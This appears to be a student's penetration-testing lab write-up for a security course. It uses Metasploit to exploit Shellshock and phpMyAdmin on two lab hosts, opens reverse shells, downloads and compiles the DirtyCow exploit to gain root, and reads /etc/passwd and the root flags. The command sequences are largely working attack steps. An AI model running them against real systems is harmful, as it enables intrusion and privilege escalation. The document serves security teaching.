## Revisiting Cupcake
```
ping 10.0.5.23
sudo nmap -sS -vvv 10.0.5.23
sudo nmap -sC -sV 10.0.5.23 -p 22,80
curl http://10.0.5.23
curl http://10.0.5.23/cgi-bin/status
```
* Find apache version, use the right exploit for it https://www.exploit-db.com/exploits/34900
```
sudo msfconsole
use exploit/multi/http/apache_mod_cgi_bash_env_exec
show options
set RHOSTS 10.0.5.23
set TARGETURI /cgi-bin/status
show payloads
ip a
set LHOST wg0
set LPORT 443
exploit
background
sessions -i
sessions -i 1
getuid
shell
id
pwd
exit
```
![image](https://user-images.githubusercontent.com/90120192/205133949-9b5eb882-4829-4d14-8f07-95d71618cb32.png)

exit to Metasploit
```
python -c 'import pty; pty.spawn("/bin/bash")'
pwd
cat /etc/passwd
uname -a
```

Initiate DirtyCow
* in another tab:
```
wget https://raw.githubusercontent.com/Firefart/dirtycow/master/dirty.c
ls
```

Metasploit terminal:
```
upload /home/champuser/sec335/week11/dirty.c /tmp/dirty.c
shell
python -c 'import pty; pty.spawn("/bin/bash")'
cd /tmp
ls
gcc dirty.c -o exploit -lcrypt -lpthread
ls
chmod +x exploit
./exploit
^c, y LEFT OFF HERE
shell
python -c 'import pty; pty.spawn("/bin/bash")'
su firefart
id
cd /root
ls
cat root-flag.txt
ls /home
```

### Deliverable 1.  A screenshot showing your session information from your foothold session and optionally, a screenshot showing your root shell.

![image](https://user-images.githubusercontent.com/90120192/205537091-c9db1125-a342-4c32-861f-b1f0f5a85c5c.png)

***
## Another Target
```
sudo nmap 10.0.5.28 -sV -sC
curl http://10.0.5.28/phpmyadmin
```
https://www.exploit-db.com/exploits/50457 

```
sudo msfconsole
search phpmyadmin
info 6
```
![image](https://user-images.githubusercontent.com/90120192/205464842-e502c595-03db-4466-8172-1eb94823af80.png)

* 6 is exploit 50457
```
use 6
show options
set USERNAME gandalf
set PASSWORD shallnotpass
set RHOSTS 10.0.5.28
set TARGETURI /phpmyadmin/
set LHOST x.x.x.x (your wg0 ip a)
set LPORT 4444
show options
save
exploit 
getuid 
shell 
id 
pwd
cat /etc/os-release
```

### Deliverable 2.  Gain a foothold on Nancurinir using Metasploit.  Provide a short video or series of screenshots that document your interactions with the target via your Metasploit session(s).  

![image](https://user-images.githubusercontent.com/90120192/205465517-23d843d1-7e6b-4832-8ed3-d62e5fa18685.png)
![image](https://user-images.githubusercontent.com/90120192/205542164-1aed2c1e-4144-4182-b649-107891d42666.png)

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
su gandalf
id
uid
```
![image](https://user-images.githubusercontent.com/90120192/205542970-829f6851-ed08-4c08-bd68-3056a7fe4211.png)
![image](https://user-images.githubusercontent.com/90120192/205543206-796fc421-6c89-4f4f-b279-dfddeae0cc35.png)

```
sudo -i 
whoami 
id 
pwd
ls
cat root-flag.txt
```
![image](https://user-images.githubusercontent.com/90120192/205543336-4f265ced-e15e-4d84-a13f-02cef8068d45.png)

*** 
### Deliverable 3.  Document Metasploit usage to include Exploit selection, Payload selection and the other SET instructions required to get your exploits and metasploit sessions to work.  Reflect on this activity and compare the relative merits of exploiting with the frameworks as compared to your hand crafted exploits.

* This was easily one of the hardest labs in this course. It was simple in nature, but I ran into so many roadblocks along the way that it just became exhausting and lethargic.
* It was easier when I scrapped the entire thing and started over, however I still had trouble on the second target